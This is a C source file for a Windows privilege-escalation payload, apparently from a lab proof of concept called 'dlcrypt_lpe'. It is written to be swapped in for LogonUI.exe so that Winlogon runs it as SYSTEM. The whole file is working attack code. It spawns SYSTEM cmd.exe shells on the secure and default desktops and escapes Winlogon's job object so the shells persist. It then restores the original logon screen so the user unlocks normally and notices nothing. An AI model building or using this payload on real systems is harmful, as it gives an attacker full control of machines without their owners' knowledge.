/*
 * spawn_shell.c v2 - drop-in replacement for C:\Windows\System32\LogonUI.exe
 *                    (dlcrypt_lpe lab PoC escalation payload).
 *
 * Context: Winlogon launches LogonUI.exe as SYSTEM on the session's Winlogon
 * (secure) desktop whenever the workstation locks or at logon. This payload is
 * that process image, so it runs as SYSTEM - but:
 *   - it starts with NO window and hidden-show semantics, so children MUST set
 *     STARTF_USESHOWWINDOW/SW_SHOW explicitly;
 *   - it runs under Winlogon's job object, which is torn down across the
 *     lock->unlock transition -> a child born into that job dies before the
 *     user ever sees it. Shell spawns therefore try CREATE_BREAKAWAY_FROM_JOB
 *     first (falling back if the job denies breakaway);
 *   - the Default desktop is hidden while locked, so we drop a shell on BOTH
 *     winsta0\Winlogon (visible immediately on the lock screen) and
 *     winsta0\Default (appears when the session is unlocked), and retry after
 *     the restored credential UI exits.
 * v1's single fixed spawn was killed by (1)+(2) and failed silently - every
 * attempt and outcome is now appended to the proof file for diagnosis.
 *
 * Self-restore: the fake image cannot overwrite itself while mapped, so the
 * original saved by dlcrypt_lpe (C:\Users\Public\dlcrypt_LogonUI.exe.bak) is
 * copied to <self>.dlcrypt_orig and run as the real credential UI on the
 * inherited secure desktop; the user unlocks normally and this stub exits.
 * Without a backup it stays resident (sleep) so Winlogon does not respawn-loop
 * this image, and keeps retrying shells meanwhile.
 *
 * GUI subsystem (silent). Build via `make` in this directory (or):
 *   x86_64-w64-mingw32-gcc -O2 -Wall -municode -mwindows -o spawn_shell.exe spawn_shell.c
 */
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>

#define BAK_PATH    L"C:\\Users\\Public\\dlcrypt_LogonUI.exe.bak"
#define PROOF_PATH  L"C:\\Users\\Public\\dlcrypt_lpe_proof.txt"
#define ORIG_SUFFIX L".dlcrypt_orig"

#define FIELD_SIZE_ARRAY(a) (sizeof(a) / sizeof((a)[0]))

static HANDLE g_log = INVALID_HANDLE_VALUE;

/* ------------------------------------------------------------- logging --- */

static void log_open(void)
{
    LARGE_INTEGER eof;
    g_log = CreateFileW(PROOF_PATH, FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE,
                        NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_log != INVALID_HANDLE_VALUE) {
        eof.QuadPart = 0;   /* FILE_APPEND_DATA already forces EOF writes */
        (void)eof;
    }
}

static void plog(const char *fmt, ...)
{
    char line[512];
    va_list ap;
    int n;
    DWORD wr;
    if (g_log == INVALID_HANDLE_VALUE)
        return;
    va_start(ap, fmt);
    n = vsnprintf(line, sizeof line - 2, fmt, ap);
    va_end(ap);
    if (n > 0) {
        if (n > (int)sizeof line - 2)
            n = (int)sizeof line - 2;
        line[n++] = '\n';
        WriteFile(g_log, line, (DWORD)n, &wr, NULL);
    }
}

static void log_identity(void)
{
    HANDLE tok = NULL;
    TOKEN_USER tu;
    DWORD len = 0;
    PSID sid = NULL;
    char name[128] = "?", dom[128] = "?", host[64] = "?";
    DWORD cn = FIELD_SIZE_ARRAY(name), cd = FIELD_SIZE_ARRAY(dom), hl = FIELD_SIZE_ARRAY(host);
    SID_NAME_USE use;

    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok) &&
        GetTokenInformation(tok, TokenUser, &tu, sizeof tu, &len))
        sid = tu.User.Sid;
    if (sid)
        LookupAccountSidA(NULL, sid, name, &cn, dom, &cd, &use);
    GetComputerNameA(host, &hl);
    plog("LogonUI replacement executed as %s\\%s on %s", dom, name, host);
    if (tok)
        CloseHandle(tok);
}

/* --------------------------------------------------------- shell spawn --- */

/* Escalating flag sets: escape the Winlogon job if permitted, else degrade.
 * (When the process is not in a job, CREATE_BREAKAWAY_FROM_JOB is ignored.) */
static const DWORD g_flagsets[4] = {
    CREATE_BREAKAWAY_FROM_JOB | CREATE_NEW_CONSOLE | CREATE_NEW_PROCESS_GROUP,
    CREATE_NEW_CONSOLE | CREATE_NEW_PROCESS_GROUP,
    CREATE_NEW_CONSOLE,
    0
};

static BOOL spawn_cmd(const WCHAR *desktop, DWORD flags)
{
    WCHAR cmdw[] = L"C:\\Windows\\System32\\cmd.exe";   /* writable: MSDN */
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    BOOL ok;
    memset(&si, 0, sizeof si);
    memset(&pi, 0, sizeof pi);
    si.cb = sizeof si;
    si.lpDesktop = (WCHAR *)desktop;         /* NULL -> inherit secure desktop  */
    si.dwFlags = STARTF_USESHOWWINDOW;       /* MUST show: LogonUI starts hidden */
    si.wShowWindow = SW_SHOW;
    ok = CreateProcessW(NULL, cmdw, NULL, NULL, FALSE, flags, NULL,
                        L"C:\\Windows\\System32", &si, &pi);
    if (ok) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);            /* detached lifetime; not our child */
    }
    return ok;
}

/* One round over both target desktops; first succeeding flag set per desktop.
 * Returns shells spawned (0..2). */
static int spawn_round(BOOL verbose)
{
    static const WCHAR *desk[2] = { L"winsta0\\Default", L"winsta0\\Winlogon" };
    static const char *dname[2] = { "Default", "Winlogon" };
    int d, f, got = 0;
    for (d = 0; d < 2; d++) {
        for (f = 0; f < 4; f++) {
            if (spawn_cmd(desk[d], g_flagsets[f])) {
                got++;
                plog("cmd.exe spawned on winsta0\\%s (flags 0x%lx)",
                     dname[d], (unsigned long)g_flagsets[f]);
                break;
            }
            if (verbose)
                plog("spawn on winsta0\\%s failed (flags 0x%lx, err %lu)",
                     dname[d], (unsigned long)g_flagsets[f], GetLastError());
        }
    }
    return got;
}

/* ------------------------------------------------ credential UI restore --- */

static HANDLE spawn_gui(const WCHAR *path)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    WCHAR *writable = (WCHAR *)path;         /* callers pass stack arrays */
    memset(&si, 0, sizeof si);
    memset(&pi, 0, sizeof pi);
    si.cb = sizeof si;
    si.lpDesktop = NULL;                     /* inherit: secure Winlogon desktop */
    if (!CreateProcessW(NULL, writable, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi))
        return NULL;
    CloseHandle(pi.hThread);
    return pi.hProcess;
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE hPrev, LPWSTR pCmd, int nShow)
{
    WCHAR self[MAX_PATH * 2], real[MAX_PATH * 2];
    DWORD n;
    int i;
    (void)hInst; (void)hPrev; (void)pCmd; (void)nShow;

    log_open();
    log_identity();

    if (spawn_round(TRUE) == 0)
        plog("initial spawn round failed on every desktop/flag combination");

    n = GetModuleFileNameW(NULL, self, FIELD_SIZE_ARRAY(self));
    if (n != 0 && n < FIELD_SIZE_ARRAY(self)) {
        wcscpy(real, self);
        wcscat(real, ORIG_SUFFIX);
        if (GetFileAttributesW(BAK_PATH) != INVALID_FILE_ATTRIBUTES &&
            CopyFileW(BAK_PATH, real, FALSE)) {
            HANDLE hui = spawn_gui(real);
            if (hui) {
                plog("original LogonUI relaunched as %S; credential prompt should appear", real);
                WaitForSingleObject(hui, INFINITE);
                CloseHandle(hui);
                plog("credential UI exited (session unlocked) - final shell retry");
                spawn_round(FALSE);
                return 0;
            }
            plog("relaunch of restored LogonUI failed (err %lu)", GetLastError());
        } else {
            plog("no usable backup at C:\\Users\\Public\\dlcrypt_LogonUI.exe.bak");
        }
    }

    plog("staying resident; retrying shells for ~2 min");
    for (i = 0; i < 60; i++) {
        Sleep(2000);
        spawn_round(FALSE);
    }
    Sleep(INFINITE);
    return 0;
}
